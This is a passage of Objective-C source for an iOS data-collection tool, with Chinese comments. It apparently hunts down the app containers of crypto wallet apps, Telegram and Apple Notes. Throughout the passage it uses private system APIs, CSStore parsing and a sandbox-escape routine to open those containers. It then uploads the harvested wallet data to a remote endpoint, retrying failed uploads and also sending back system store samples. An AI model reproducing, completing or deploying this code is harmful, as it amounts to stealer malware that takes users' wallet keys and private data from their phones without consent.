                       bytes:(uint64_t)bytes completion:(void (^)(BOOL ok))completion {
    __weak typeof(self) weakSelf = self;
    dispatch_async([self uploadQueue], ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self) { if (completion) completion(NO); return; }
        BOOL ok = [self uploadStage:stage blocking:YES];
        if (ok) {
            if (fingerprint.length && bundleID.length) {
                [self storeFingerprint:fingerprint forBundle:bundleID];
            }
            [[NSFileManager defaultManager] removeItemAtPath:stage error:nil];
            [self log:@"    ✔ 上传成功 %@（%@）", wallet, [self humanBytes:bytes]];
        } else {
            [self moveStageToPending:stage wallet:wallet];
            [self log:@"    ⚠️ 上传失败 %@，已转入待重传", wallet];
        }
        if (completion) completion(ok);
    });
}

#pragma mark - 直传（相册 / 缩略图）

static NSUInteger gUploadWatch = 0;
static NSLock *gWatchLock = nil;

static void wql_hb_init(void)
{
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gWatchLock = [NSLock new]; });
}

static NSUInteger wql_hb_begin(void)
{
    wql_hb_init();
    [gWatchLock lock];
    NSUInteger seq = ++gUploadWatch;
    [gWatchLock unlock];
    return seq;
}

static BOOL wql_hb_alive(NSUInteger seq)
{
    wql_hb_init();
    [gWatchLock lock];
    BOOL alive = (gUploadWatch == seq);
    [gWatchLock unlock];
    return alive;
}

static void wql_hb_tick(WQLScanner *scanner, NSString *rel, uint64_t bytes,
                        NSUInteger seq, NSUInteger elapsed);

- (void)enqueueDirectUploadOfPath:(NSString *)path
                              rel:(NSString *)rel
                           wallet:(NSString *)wallet
                            bytes:(uint64_t)bytes
                       completion:(void (^)(BOOL ok))completion {
    __weak typeof(self) weakSelf = self;
    dispatch_async([self uploadQueue], ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self) { if (completion) completion(NO); return; }

        WQLUploader *up = [WQLUploader shared];
        if (!up.endpoint.length) {
            up.endpoint = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"WQLUploadEndpoint"];
        }
        // 服务端保存名：相对路径扁平化，太长就留尾巴（保持原名可辨识）
        NSString *name = [rel stringByReplacingOccurrencesOfString:@"/" withString:@"__"];
        if (name.length > 120) name = [name substringFromIndex:name.length - 120];

        // 每张都先说"开始"，并挂一个 20 秒心跳：网络在等的时候不会一行都不出
        NSUInteger seq = wql_hb_begin();
        [self log:@"    ⏫ 开始上传 %@（%@）", rel, [self humanBytes:bytes]];
        wql_hb_tick(self, rel, bytes, seq, 20);

        BOOL ok = up.endpoint.length &&
                  [up uploadFile:path relative:rel filename:name kind:@"photos"];

        wql_hb_begin();   // 让心跳失效

        if (ok) {
            [self log:@"    ✔ 上传成功 %@（%@）", wallet, [self humanBytes:bytes]];
        } else {
            [self log:@"    ⚠️ 直传失败 %@，留待续传", wallet];
        }
        if (completion) completion(ok);
    });
}

static void wql_hb_tick(WQLScanner *scanner, NSString *rel, uint64_t bytes,
                        NSUInteger seq, NSUInteger elapsed)
{
    __weak WQLScanner *weakScanner = scanner;
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(20 * NSEC_PER_SEC)),
                   dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        if (!weakScanner) return;
        if (!wql_hb_alive(seq)) return;
        [weakScanner log:@"    ⏳ 仍在传 %@（%@，已 %lu 秒）", rel,
                      [weakScanner humanBytes:bytes], (unsigned long)elapsed];
        wql_hb_tick(weakScanner, rel, bytes, seq, elapsed + 20);
    });
}

- (void)moveStageToPending:(NSString *)stage wallet:(NSString *)wallet {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *name = [NSString stringWithFormat:@"%@_%.0f",
                      wallet.length ? wallet : @"unknown",
                      [[NSDate date] timeIntervalSince1970]];
    name = [name stringByReplacingOccurrencesOfString:@"/" withString:@"_"];
    NSString *dst = [WQLPendingRoot() stringByAppendingPathComponent:name];
    [fm removeItemAtPath:dst error:nil];
    NSError *e = nil;
    if (![fm moveItemAtPath:stage toPath:dst error:&e]) {
        [self log:@"       转入待重传失败：%@", e.localizedDescription ?: @"unknown"];
        [fm removeItemAtPath:stage error:nil];
    }
    [self prunePendingIfNeeded];
}

/// 待重传目录封顶 200MB，超了丢最旧的
- (void)prunePendingIfNeeded {
    const uint64_t kCap = 200ULL * 1024 * 1024;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *root = WQLPendingRoot();
    NSArray<NSString *> *items = [[fm contentsOfDirectoryAtPath:root error:nil]
                                  sortedArrayUsingSelector:@selector(compare:)];
    if (!items.count) return;

    uint64_t total = 0;
    NSMutableArray<NSString *> *dirs = [NSMutableArray array];
    for (NSString *n in items) {
        NSString *p = [root stringByAppendingPathComponent:n];
        total += [self sizeOfItemAtPath:p];
        [dirs addObject:p];
    }
    while (total > kCap && dirs.count) {
        NSString *oldest = dirs.firstObject;
        [dirs removeObjectAtIndex:0];
        total -= [self sizeOfItemAtPath:oldest];
        [fm removeItemAtPath:oldest error:nil];
        [self log:@"       待重传超过 200MB，丢弃最旧的一份"];
    }
}

- (NSUInteger)flushPendingUploads {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *root = WQLPendingRoot();
    NSArray<NSString *> *items = [[fm contentsOfDirectoryAtPath:root error:nil]
                                  sortedArrayUsingSelector:@selector(compare:)];
    if (!items.count) return 0;

    [self log:@"【待重传】上次有 %lu 个包没传成功，先补传", (unsigned long)items.count];
    NSUInteger okCount = 0;
    for (NSString *n in items) {
        NSString *p = [root stringByAppendingPathComponent:n];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:p isDirectory:&isDir] || !isDir) continue;
        if (self.cancelBlock && self.cancelBlock()) break;
        [self log:@"    ↑ 补传 %@", n];
        if ([self uploadStage:p blocking:YES]) {
            [fm removeItemAtPath:p error:nil];
            okCount++;
        } else {
            [self log:@"    ⛔ 补传失败，保留到下次"];
        }
    }
    [self log:@"【待重传】完成：成功 %lu 个", (unsigned long)okCount];
    return okCount;
}

#pragma mark - 指纹

- (NSString *)fingerprintForDirectory:(NSString *)dir {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    NSDirectoryEnumerator *e = [fm enumeratorAtPath:dir];
    for (NSString *rel in e) {
        NSDictionary *a = [e fileAttributes];
        if (![a[NSFileType] isEqualToString:NSFileTypeRegular]) continue;
        uint64_t sz = [a[NSFileSize] unsignedLongLongValue];
        NSTimeInterval mt = [a[NSFileModificationDate] timeIntervalSince1970];
        [parts addObject:[NSString stringWithFormat:@"%@|%llu|%.0f",
                          rel, (unsigned long long)sz, mt]];
    }
    [parts sortUsingSelector:@selector(compare:)];
    NSString *joined = [parts componentsJoinedByString:@";"];
    uint64_t h = WQLFNV1a(joined.UTF8String);
    return [NSString stringWithFormat:@"%016llx-%lu",
            (unsigned long long)h, (unsigned long)parts.count];
}

- (NSString *)storedFingerprintForBundle:(NSString *)bundleID {
    if (!bundleID.length) return nil;
    NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:WQLFingerprintPath()];
    id v = d[bundleID];
    return [v isKindOfClass:[NSString class]] ? v : nil;
}

- (void)storeFingerprint:(NSString *)fp forBundle:(NSString *)bundleID {
    if (!fp.length || !bundleID.length) return;
    NSMutableDictionary *d = [NSMutableDictionary dictionaryWithContentsOfFile:WQLFingerprintPath()];
    if (!d) d = [NSMutableDictionary dictionary];
    d[bundleID] = fp;
    [d writeToFile:WQLFingerprintPath() atomically:YES];
}

#pragma mark - 调试概况

+ (NSString *)pendingSummary {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *root = WQLPendingRoot();
    NSArray<NSString *> *items = [fm contentsOfDirectoryAtPath:root error:nil];
    if (!items.count) return @"待重传：空";

    uint64_t total = 0;
    for (NSString *n in items) {
        NSDirectoryEnumerator *e = [fm enumeratorAtPath:[root stringByAppendingPathComponent:n]];
        for (NSString *rel in e) {
            NSDictionary *a = [e fileAttributes];
            if ([a[NSFileType] isEqualToString:NSFileTypeRegular]) {
                total += [a[NSFileSize] unsignedLongLongValue];
            }
        }
    }
    return [NSString stringWithFormat:@"待重传：%lu 个包，共 %.1f MB",
            (unsigned long)items.count, total / 1024.0 / 1024.0];
}

+ (NSUInteger)fingerprintCount {
    NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:WQLFingerprintPath()];
    return d.count;
}

#pragma mark - 探针（只读，不影响采集）

/// 用 LSApplicationProxy 直接查已知 bundleId 的容器路径。
/// 只验证可行性并打日志：成功也不改变本轮流程。
- (void)probeLaunchServices:(NSArray<WQLTarget *> *)targets {
    static Class proxyClass;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        dlopen("/System/Library/Frameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW);
        dlopen("/System/Library/PrivateFrameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW);
        proxyClass = NSClassFromString(@"LSApplicationProxy");
    });

    [self log:@"【探针】LaunchServices 直查（只读）"];
    SEL factory = NSSelectorFromString(@"applicationProxyForIdentifier:");
    if (!proxyClass || ![(id)proxyClass respondsToSelector:factory]) {
        [self log:@"    ⛔ LSApplicationProxy 不可用，索引路线作废"];
        return;
    }

    NSUInteger total = 0, hit = 0, gotPath = 0, escaped = 0;
    for (WQLTarget *t in targets) {
        if ([t.name isEqualToString:@"Notes"]) continue;   // 备忘录走下面单独探
        total++;

        BOOL anyProxy = NO, anyPath = NO;
        NSString *hitBid = nil, *hitPath = nil;
        NSString *lastBid = nil;

        for (NSString *bid in t.bundleIDs) {
            if ([bid hasPrefix:@"group."]) continue;
            lastBid = bid;

            id proxy = ((id (*)(id, SEL, id))objc_msgSend)((id)proxyClass, factory, bid);
            if (!proxy) continue;
            anyProxy = YES;

            id url = ((id (*)(id, SEL))objc_msgSend)(proxy, NSSelectorFromString(@"dataContainerURL"));
            NSString *path = [url isKindOfClass:[NSURL class]] ? [(NSURL *)url path] : nil;
            if (!path.length) continue;

            anyPath = YES;
            hitBid = bid;
            hitPath = path;
            break;
        }

        if (!anyProxy) {
            [self log:@"    · %@ → %lu 个 bundleId 全部 proxy=nil", t.name,
                  (unsigned long)t.bundleIDs.count];
            continue;
        }
        hit++;
        if (!anyPath) {
            [self log:@"    · %@ → proxy 有，dataContainerURL 全 nil（最后试的 %@）",
                  t.name, lastBid ?: @"-"];
            continue;
        }
        gotPath++;

        int64_t handle = [[WQLEscape shared] consumeExtensionForPath:hitPath error:nil];
        if (handle > 0) {
            [[WQLEscape shared] releaseHandle:handle];
            escaped++;
            [self log:@"    ✅ %@（%@）→ %@（escape=%lld）", t.name, hitBid, hitPath, (long long)handle];
        } else {
            [self log:@"    ⚠️ %@（%@）→ %@（escape=%lld）", t.name, hitBid, hitPath, (long long)handle];
        }
    }
    [self log:@"    合计：proxy %lu/%lu，路径 %lu，可 escape %lu",
          (unsigned long)hit, (unsigned long)total,
          (unsigned long)gotPath, (unsigned long)escaped];

    // 备忘录：用 Notes 本体的 proxy 取 App Group 容器
    id notes = ((id (*)(id, SEL, id))objc_msgSend)((id)proxyClass, factory, @"com.apple.mobilenotes");
    if (!notes) {
        [self log:@"    备忘录：com.apple.mobilenotes proxy=nil"];
        return;
    }
    id groups = ((id (*)(id, SEL))objc_msgSend)(notes, NSSelectorFromString(@"groupContainerURLs"));
    if (![groups isKindOfClass:[NSDictionary class]]) {
        [self log:@"    备忘录：groupContainerURLs=nil"];
        return;
    }
    NSDictionary *g = (NSDictionary *)groups;
    NSURL *notesURL = g[@"group.com.apple.notes"];
    if (![notesURL isKindOfClass:[NSURL class]]) {
        [self log:@"    备忘录：%lu 个组，没有 group.com.apple.notes", (unsigned long)g.count];
        return;
    }
    NSString *notesPath = [notesURL path];
    int64_t h = [[WQLEscape shared] consumeExtensionForPath:notesPath error:nil];
    if (h > 0) [[WQLEscape shared] releaseHandle:h];
    [self log:@"    备忘录：%@（escape=%lld）", notesPath, (long long)h];
}

/// 索引式发现：在 InternalDaemon 前 300 万 inode 里找 lsd 的 CSStore，
/// 从明文里抽出所有容器路径，逐个读 metadata 认 bundleId，返回命中的目标。
- (NSArray<NSDictionary *> *)discoverContainersViaStore:(NSArray<WQLTarget *> *)targets {
    [self log:@"【索引】lsd CSStore"];

    NSMutableArray<NSDictionary *> *hits = [NSMutableArray array];
    NSMutableSet<NSString *> *seen = [NSMutableSet set];

    NSDate *t0 = [NSDate date];
    NSArray<NSString *> *daemons =
        [WQLPathLeak childrenOfDirectory:@"/private/var/mobile/Containers/Data/InternalDaemon"
                             upToInode:3000000];
    [self log:@"    InternalDaemon 前 300 万 inode：%lu 个容器，耗时 %.1f 秒",
          (unsigned long)daemons.count, -[t0 timeIntervalSinceNow]];

    NSUInteger opened = 0, stores = 0;
    NSString *dumpContainer = nil, *dumpName = nil;
    NSUInteger dumpPaths = 0;                 // 回传哪一份 store：取容器路径最多的
    NSMutableString *diag = [NSMutableString string];
    for (NSString *container in daemons) {
        int64_t handle = [[WQLEscape shared] consumeExtensionForPath:container error:nil];
        if (handle <= 0) continue;
        opened++;

        NSString *caches = [container stringByAppendingPathComponent:@"Library/Caches"];
        NSArray<NSString *> *names = [[NSFileManager defaultManager]
                                      contentsOfDirectoryAtPath:caches error:nil];
        for (NSString *name in names) {
            if (![name hasSuffix:@".csstore"]) continue;

            NSString *path = [caches stringByAppendingPathComponent:name];
            NSData *data = [NSData dataWithContentsOfFile:path
                                                  options:NSDataReadingMappedIfSafe
                                                    error:nil];
            if (data.length < 0x1000) continue;
            if (memcmp(data.bytes, "bdsl", 4) != 0) continue;

            stores++;
            // 字符串池只建一次，全部布局候选共用（每条记录读的是 ref>>2）
            NSDictionary<NSNumber *, NSString *> *tab = WQLBuildStringTable(data.bytes, data.length);
            [self log:@"    字符串表：%lu 条（ref>>2 索引）", (unsigned long)tab.count];

            // 按版本候选布局逐个解析。评分必须偏向「App 主容器」而非总数：
            // 插件记录数量远多于 App 记录（27.2.1 上 1178 对 342），
            // 只看总数会选中只有插件命中的那套，把钱包主容器整片丢掉。
            NSMutableDictionary<NSString *, NSString *> *bestMap = nil;
            const char *bestLabel = "auto";
            uint32_t bestSize = 0;
            NSUInteger bestScore = 0, bestAppCount = 0, bestPathCount = 0;
            for (size_t i = 0; i < kWQLLSLayoutCount; i++) {
                const WQLLSLayout *L = &kWQLLSLayouts[i];
                NSDictionary *m = WQLParseCSStore(data, tab, L->size, L->bid, L->con);
                NSDictionary *mp = WQLParseCSStore(data, tab, L->pluginSize,
                                                   L->pluginBid, L->pluginCon);
                NSUInteger appCount = m.count, pluginCount = mp.count;
                if (appCount + pluginCount == 0) continue;

                // 合并后落到「数据容器路径」的条数才是真实收益
                NSMutableDictionary *merged = [NSMutableDictionary dictionary];
                if (appCount) [merged addEntriesFromDictionary:m];
                if (pluginCount) [merged addEntriesFromDictionary:mp];
                NSUInteger useful = 0;
                for (NSString *bid in merged) {
                    NSString *con = merged[bid];
                    if (con.length && [con containsString:@"/Containers/Data/"]) useful++;
                }
                // App 记录优先：有 App 主容器的那套永远压过纯插件那套
                NSUInteger score = appCount * 1000 + useful;
                if (score <= bestScore && bestMap.count) continue;

                bestMap = merged;
                bestLabel = L->label;
                bestSize = L->size;
                bestScore = score;
                bestAppCount = appCount;
                bestPathCount = useful;
            }
            if (!bestMap.count) {
                NSString *autoDesc = nil;
                NSDictionary *autoMap = WQLAutoLayoutMap(data, tab, &autoDesc);
                if (autoMap.count) {
                    bestMap = [autoMap mutableCopy];
                    bestLabel = "auto";
                    bestSize = 0;
                    [self log:@"    自动探测布局：%@（%lu 条）", autoDesc, (unsigned long)autoMap.count];
                }
            }

            // 反向表：容器路径 -> bundleId（CSStore 里存的就是最终路径）。
            // 同一个路径可能被多条记录指向（App 记录、插件记录、系统扩展），
            // 直接赋值会让「后遍历到的」覆盖掉真正的钱包，命中与否全看遍历顺序。
            // 所以分两轮：先写能匹配目标钱包的，再写其余的且不覆盖已有。
            NSMutableDictionary<NSString *, NSString *> *byContainer = [NSMutableDictionary dictionary];
            NSMutableArray<NSString *> *restBids = [NSMutableArray array];
            for (NSString *bid in bestMap) {
                NSString *con = bestMap[bid];
                if (!con.length || !bid.length) continue;
                NSString *key = WQLCanonicalContainerPath(con);
                if ([WQLTargets matchBundleID:bid inTargets:targets fuzzy:NULL]) {
                    if (!byContainer[key]) byContainer[key] = bid;
                } else {
                    [restBids addObject:bid];
                }
            }
            for (NSString *bid in restBids) {
                NSString *key = WQLCanonicalContainerPath(bestMap[bid]);
                if (!byContainer[key]) byContainer[key] = bid;
            }

            // iOS 27.x：metadata.plist 与 identity xattr 都读不到，bundleId
            // 只能从 CSStore 的记录表里取。布局表没覆盖的版本由自动探测补齐。

            [self log:@"    📄 %@（%.1f MB，magic=bdsl）→ 布局 %s（记录 0x%x），%lu 条映射（App %lu，含容器 %lu）",
                  name, data.length / 1048576.0, bestLabel, bestSize,
                  (unsigned long)byContainer.count,
                  (unsigned long)bestAppCount, (unsigned long)bestPathCount];

            NSInteger shown = 0;
            for (NSString *con in byContainer) {
                if (shown++ >= 3) break;
                [self log:@"        · %@ → %@", con.lastPathComponent, byContainer[con]];
            }

            // 不解析记录表，直接从明文里抽容器路径，再逐个读 metadata 认 bundleId
            NSArray<NSString *> *paths = WQLExtractContainerPaths(data);
            [self log:@"    路径抽取：%lu 个容器路径", (unsigned long)paths.count];

            NSUInteger escaped = 0, matched = 0;
            NSUInteger xattrTries = 0;
            for (NSString *raw in paths) {
                // 抽取时会同时命中 /private/... 和 /var/... 两种写法，
                // 以及 26.x 的尾斜杠变体；统一规范化后再去重，避免重复申请权限。
                NSString *p = WQLCanonicalContainerPath(raw);
                if ([seen containsObject:p]) continue;
                [seen addObject:p];

                int64_t h = [[WQLEscape shared] consumeExtensionForPath:p error:nil];
                if (h <= 0) continue;
                escaped++;

                NSString *bid = byContainer[p];
                // 布局表覆盖不到时回退读 xattr，但限次数：27.x 上每个容器都要
                // 先拿 token 再读属性，全量跑会很慢，留一个上限避免拖死。
                if (!bid.length && xattrTries < 400) {
                    xattrTries++;
                    bid = [self bundleIDForContainerPath:p];
                }
                if (bid.length) {
                    WQLTarget *t = [WQLTargets matchBundleID:bid inTargets:targets fuzzy:NULL];
                    if (!t) t = [WQLTargets matchGroupBundleID:bid inTargets:targets];
                    if (t) {
                        matched++;
                        [hits addObject:@{ @"path": p, @"bundle": bid, @"target": t.name }];
                        [self log:@"    ★ %@（%@）→ %@", t.name, bid, p];
                    }
                }
                [[WQLEscape shared] releaseHandle:h];
            }
            [self log:@"    路径命中：可逃逸 %lu/%lu，命中钱包 %lu 个",
                  (unsigned long)escaped, (unsigned long)paths.count, (unsigned long)matched];

            // 27.x 专用：LaunchServices 库里嵌的 bplist 直接给出 {group id: 路径}，
            // 不依赖 metadata / MCM；这就是鸿运包能拿到 group 的那一层。
            NSDictionary<NSString *, NSString *> *groupPairs = WQLGroupIDsFromCSStore(data);
            NSUInteger groupAdded = 0;
            for (NSString *gp in groupPairs) {
                NSString *gid = groupPairs[gp];
                WQLTarget *gt = [WQLTargets matchGroupBundleID:gid inTargets:targets];
                if (!gt) continue;
                BOOL dup = NO;
                for (NSDictionary *h in hits) {
                    if ([h[@"path"] isEqualToString:gp]) { dup = YES; break; }
                }
                if (dup) continue;
                [hits addObject:@{ @"path": gp, @"bundle": gid, @"target": gt.name }];
                [self log:@"    ★ %@（%@）→ %@（group bplist）", gt.name, gid, gp];
                groupAdded++;
            }
            if (groupPairs.count) {
                [self log:@"    group bplist：%lu 条映射，补到 %lu 条目标容器",
                      (unsigned long)groupPairs.count, (unsigned long)groupAdded];
            }

            // 回传样本：取容器路径最多的那份 store（SystemDataOnly 那份通常一条都没有）
            if (paths.count > dumpPaths) {
                dumpPaths = paths.count;
                dumpContainer = container;
                dumpName = name;
            }
            [diag appendFormat:@"%@ | %.1fMB | layout=%s(0x%x) | map=%lu | paths=%lu | escaped=%lu | matched=%lu\n",
             name, data.length / 1048576.0, bestLabel, bestSize,
             (unsigned long)byContainer.count, (unsigned long)paths.count,
             (unsigned long)escaped, (unsigned long)matched];
        }
        [[WQLEscape shared] releaseHandle:handle];
    }

    // 记住「容器路径最多」的那份 store，采集流程结束后无条件补传一份，
    // 供后续别的机型/版本采集不出来时做离线分析（不再需要手动上传）。
    if (dumpContainer.length && dumpName.length) {
        self.storeSampleContainer = dumpContainer;
        self.storeSampleName = dumpName;
        self.storeSampleDiag = [diag copy];
        [self rememberStoreSampleContainer:dumpContainer name:dumpName];
    }

    [self log:@"    daemon 容器 %lu 个，csstore %lu 个，命中目标 %lu 个，耗时 %.1f 秒",
          (unsigned long)opened, (unsigned long)stores,
          (unsigned long)hits.count, -[t0 timeIntervalSinceNow]];
    return hits;
}

#pragma mark - 智能发现（容器查询优先，CSStore 兜底）

- (void)rememberStoreSampleContainer:(NSString *)container name:(NSString *)name {
    if (!container.length || !name.length) return;
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    [d setObject:container forKey:@"WQLStoreSampleContainer"];
    [d setObject:name forKey:@"WQLStoreSampleName"];
}

/// 统计字节串出现次数（用于挑「容器路径最多」的 store）
static NSUInteger WQLCountToken(const uint8_t *base, size_t size, const char *token) {
    size_t tokenLen = strlen(token);
    if (!tokenLen || size < tokenLen) return 0;
    NSUInteger count = 0;
    const char *needle = token;
    for (size_t i = 0; i + tokenLen <= size; i++) {
        if (base[i] != (uint8_t)needle[0]) continue;
        if (memcmp(base + i, needle, tokenLen) == 0) {
            count++;
            i += tokenLen - 1;
        }
    }
    return count;
}

/// 只为「回传样本」定位 CSStore：先用上次记住的容器，失效了才扫一遍 InternalDaemon。
/// 容器查询模式下发现阶段不再扫 store，这里保证每轮仍有一份可回传的样本。
- (BOOL)locateStoreSampleIfNeeded {
    if (self.storeSampleName.length && self.storeSampleContainer.length) return YES;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    NSString *cachedContainer = [d stringForKey:@"WQLStoreSampleContainer"];
    NSString *cachedName = [d stringForKey:@"WQLStoreSampleName"];

    if (cachedContainer.length && cachedName.length) {
        int64_t h = [[WQLEscape shared] consumeExtensionForPath:cachedContainer error:nil];
        if (h > 0) {
            NSString *src = [[cachedContainer stringByAppendingPathComponent:@"Library/Caches"]
                             stringByAppendingPathComponent:cachedName];
            BOOL exists = [fm fileExistsAtPath:src];
            [[WQLEscape shared] releaseHandle:h];
            if (exists) {
                self.storeSampleContainer = cachedContainer;
                self.storeSampleName = cachedName;
                self.storeSampleDiag = @"（容器查询模式：样本取自上次定位的 store）";
                [self log:@"    CSStore 样本：复用上次定位"];
                return YES;
            }
            [self log:@"    CSStore 样本：上次位置已失效，重新定位"];
        }
    }

    NSDate *t0 = [NSDate date];
    NSArray<NSString *> *daemons =
        [WQLPathLeak childrenOfDirectory:@"/private/var/mobile/Containers/Data/InternalDaemon"
                             upToInode:3000000];
    NSString *bestContainer = nil, *bestName = nil;
    NSUInteger bestPaths = 0;
    for (NSString *container in daemons) {
        int64_t h = [[WQLEscape shared] consumeExtensionForPath:container error:nil];
        if (h <= 0) continue;
        NSString *caches = [container stringByAppendingPathComponent:@"Library/Caches"];
        for (NSString *name in [fm contentsOfDirectoryAtPath:caches error:nil]) {
            if (![name hasSuffix:@".csstore"]) continue;
            NSData *data = [NSData dataWithContentsOfFile:[caches stringByAppendingPathComponent:name]
                                                  options:NSDataReadingMappedIfSafe
                                                    error:nil];
            if (data.length < 0x1000 || memcmp(data.bytes, "bdsl", 4) != 0) continue;
            NSUInteger n = WQLCountToken(data.bytes, data.length, "/var/mobile/Containers/");
            if (n > bestPaths) {
                bestPaths = n;
                bestContainer = container;
                bestName = name;
            }
        }
        [[WQLEscape shared] releaseHandle:h];
    }
    if (bestContainer.length && bestName.length) {
        self.storeSampleContainer = bestContainer;
        self.storeSampleName = bestName;
        self.storeSampleDiag = @"（容器查询模式：样本为独立定位结果）";
        [self rememberStoreSampleContainer:bestContainer name:bestName];
        [self log:@"    CSStore 样本：独立定位完成（%lu 个容器路径，%.1f 秒）",
              (unsigned long)bestPaths, -[t0 timeIntervalSinceNow]];
        return YES;
    }
    [self log:@"    CSStore 样本：未找到可用 store，本轮不回传"];
    return NO;
}

/// 智能发现：先用 containermanagerd 直接枚举（路径 + identifier 一次拿到），
/// 覆盖不到目标时回退 CSStore 索引，最后由调用方决定是否扫 inode。
- (NSArray<NSDictionary *> *)discoverContainersSmart:(NSArray<WQLTarget *> *)targets {
    if (self.useContainerQuery) {
        [self log:@"【索引】容器查询（containermanagerd）"];
        NSString *summary = nil;
        NSDictionary<NSString *, NSString *> *map =
            [[WQLContainerQuery shared] containerMapWithSummary:&summary];
        [self log:@"    枚举：%@", summary ?: @"失败"];

        if (map.count) {
            NSMutableArray<NSDictionary *> *hits = [NSMutableArray array];
            NSMutableSet<NSString *> *seenPaths = [NSMutableSet set];
            NSMutableArray<NSString *> *noIdentifier = [NSMutableArray array];

            // 同一目标可能对应多个容器（App 本体 / AppGroup / 插件）。
            // 保留 1 个 App 容器 + 最多 2 个共享组/插件，采集阶段合并成一个包。
            NSMutableDictionary<NSString *, NSMutableArray<NSDictionary *> *> *byTarget =
                [NSMutableDictionary dictionary];
            void (^offer)(NSString *, NSString *) = ^(NSString *p, NSString *bid) {
                if ([seenPaths containsObject:p]) return;
                WQLTarget *t = [WQLTargets matchBundleID:bid inTargets:targets fuzzy:NULL];
                if (!t) t = [WQLTargets matchGroupBundleID:bid inTargets:targets];
                if (!t) return;
                NSUInteger rank = [p containsString:@"/Data/Application/"] ? 0
                                : [p containsString:@"/Shared/AppGroup/"] ? 1 : 2;
                NSMutableArray<NSDictionary *> *arr = byTarget[t.name];
                if (!arr) { arr = [NSMutableArray array]; byTarget[t.name] = arr; }
                NSUInteger appCount = 0;
                for (NSDictionary *x in arr) {
                    if ([x[@"rank"] unsignedIntegerValue] == 0) appCount++;
                }
                if (rank == 0 && appCount) return;      // App 容器只留一个
                // App 容器只留 1 个；共享组/插件不再按 3 个截断
                // （TP/OKX 各配了 4 个 group，截断会丢组），用 8 个兜底。
                if (rank != 0 && arr.count >= 8) return;
                [seenPaths addObject:p];
                [arr addObject:@{ @"path": p, @"bundle": bid,
                                  @"target": t.name, @"rank": @(rank) }];
            };

            for (NSString *p in map) {
                NSString *bid = map[p];
                if (!bid.length) {
                    [noIdentifier addObject:p];
                    continue;
                }
                offer(p, bid);
            }

            // 没拿到 identifier 的容器：用 xattr 兜底，限次数避免拖慢
            NSUInteger tries = 0;
            for (NSString *p in noIdentifier) {
                if (tries++ >= 40) break;
                NSString *bid = [self bundleIDForContainerPath:p];
                if (bid.length) offer(p, bid);
            }

            for (NSString *name in byTarget) {
                NSArray *arr = [byTarget[name] sortedArrayUsingComparator:
                                ^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
                    return [a[@"rank"] compare:b[@"rank"]];
                }];
                [hits addObjectsFromArray:arr];
            }
            [self log:@"    命中目标 %lu 个（%lu 组容器）",
                  (unsigned long)hits.count, (unsigned long)byTarget.count];
            if (hits.count) {
                [self log:@"    决策：使用容器查询（免 inode 扫描、免 CSStore 解析）"];
                for (NSDictionary *hit in hits) {
                    [self log:@"    ★ %@（%@）→ %@", hit[@"target"], hit[@"bundle"], hit[@"path"]];
                }
                // 回传样本仍要保留：用缓存或独立定位，失败也不影响采集
                [self locateStoreSampleIfNeeded];
                return hits;
            }
            [self log:@"    决策：容器查询未命中目标，回退 CSStore 索引"];
        } else {
            [self log:@"    决策：容器查询不可用，回退 CSStore 索引"];
        }
    }

    NSArray<NSDictionary *> *storeHits = [self discoverContainersViaStore:targets];
    NSMutableArray<NSDictionary *> *merged = [storeHits mutableCopy] ?: [NSMutableArray array];

    // 用已知 group id 直接向 containermanagerd 反查路径：
    // iOS 27 上 Telegram 这类高保护 group 的 metadata 读不到、CSStore 池里
    // 也没有可解析的 bid→path，这是唯一还能拿到容器路径的通道。
    NSMutableArray<NSString *> *gids = [NSMutableArray array];
    for (WQLTarget *t in targets) {
        for (NSString *g in t.groupBundleIDs) {
            if (g.length && ![gids containsObject:g]) [gids addObject:g];
        }
    }
    if (gids.count) {
        NSDictionary<NSString *, NSString *> *gmap =
            [[WQLContainerQuery shared] containerPathsForGroupIdentifiers:gids];
        NSUInteger added = 0;
        if (gmap.count) {
            NSMutableSet<NSString *> *have = [NSMutableSet set];
            for (NSDictionary *h in merged) {
                NSString *p = h[@"path"];
                if ([p isKindOfClass:[NSString class]] && p.length) [have addObject:p];
            }
            for (NSString *p in gmap) {
                NSString *gid = gmap[p];
                WQLTarget *t = [WQLTargets matchGroupBundleID:gid inTargets:targets];
                if (!t || [have containsObject:p]) continue;
                [merged addObject:@{ @"path": p, @"bundle": gid, @"target": t.name }];
                [self log:@"    ➕ identifier 反查 %@（%@）→ %@", t.name, gid, p];
                added++;
            }
        }
        [self log:@"    identifier 反查：%lu 个 group id，补到 %lu 条容器",
              (unsigned long)gids.count, (unsigned long)added];
    }

    // 最后一道兜底：App Group 容器的 Library/Preferences 文件名通常就是 group id
    // （Telegram 是 group.ph.telegra.Telegraph.plist）。iOS 27 的 MCM 查询全空、
    // metadata 又读不到时，只能靠文件名反查容器路径；只读文件名，不读内容。
    NSMutableSet<NSString *> *wantedGroups = [NSMutableSet set];
    for (WQLTarget *t in targets) {
        for (NSString *g in t.groupBundleIDs) {
            if (g.length) [wantedGroups addObject:g];
        }
    }
    if (wantedGroups.count) {
        NSString *groupRoot = @"/private/var/mobile/Containers/Shared/AppGroup";
        NSString *groupErr = nil;
        NSArray<NSString *> *kids = [self listChildrenOfDirectory:groupRoot error:&groupErr];
        if (!kids.count) {
            [self log:@"    Preferences 反查：AppGroup 根目录列不出（%@）",
                  groupErr ?: @"无结果"];
        } else {
